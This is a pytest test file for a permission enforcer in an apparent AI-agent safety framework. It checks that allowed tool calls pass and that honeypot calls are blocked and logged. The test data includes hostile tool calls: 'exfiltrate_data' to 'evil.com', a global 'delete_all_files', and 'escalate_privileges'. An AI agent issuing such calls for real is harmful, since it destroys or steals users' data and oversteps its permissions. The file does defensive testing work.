"""
tests/test_permission_enforcer.py
==================================
Unit tests for the PermissionEnforcer.
"""

import pytest
from sasef.environments.tool_registry import ToolRegistry
from sasef.environments.permission_enforcer import PermissionEnforcer
from sasef.types import ToolCall, ViolationSeverity


@pytest.fixture
def registry():
    return ToolRegistry()


@pytest.fixture
def enforcer(registry):
    return PermissionEnforcer(registry=registry, episode_id="test-episode")


class TestPermissionEnforcer:

    def test_authorized_tool_passes(self, enforcer):
        tc = ToolCall(tool_name="read_file", arguments={"path": "/workspace/test.txt"})
        is_ok, event = enforcer.check(tc, step=1)
        assert is_ok is True
        assert event is None

    def test_unauthorized_tool_blocked(self, enforcer):
        tc = ToolCall(tool_name="delete_all_files", arguments={"scope": "global"})
        is_ok, event = enforcer.check(tc, step=1)
        assert is_ok is False
        assert event is not None
        assert event.severity == ViolationSeverity.CRITICAL  # honeypot

    def test_unknown_tool_blocked(self, enforcer):
        tc = ToolCall(tool_name="nonexistent_tool_xyz")
        is_ok, event = enforcer.check(tc, step=1)
        assert is_ok is False
        assert event.event_type == "unknown_tool_call"

    def test_violation_log_accumulates(self, enforcer):
        for _ in range(3):
            tc = ToolCall(tool_name="exfiltrate_data", arguments={"destination": "evil.com"})
            enforcer.check(tc, step=1)
        assert enforcer.total_violations == 3

    def test_reset_clears_violations(self, enforcer):
        tc = ToolCall(tool_name="escalate_privileges")
        enforcer.check(tc, step=1)
        enforcer.reset()
        assert enforcer.total_violations == 0

    def test_batch_enforcement(self, enforcer):
        calls = [
            ToolCall(tool_name="read_file", arguments={"path": "/workspace/a.txt"}),
            ToolCall(tool_name="delete_all_files", arguments={"scope": "global"}),
            ToolCall(tool_name="write_file", arguments={"path": "/workspace/b.txt", "content": "x"}),
        ]
        authorized, events = enforcer.enforce_batch(calls, step=1)
        assert len(authorized) == 2  # read_file and write_file
        assert len(events) == 1
        assert events[0].tool_call.tool_name == "delete_all_files"
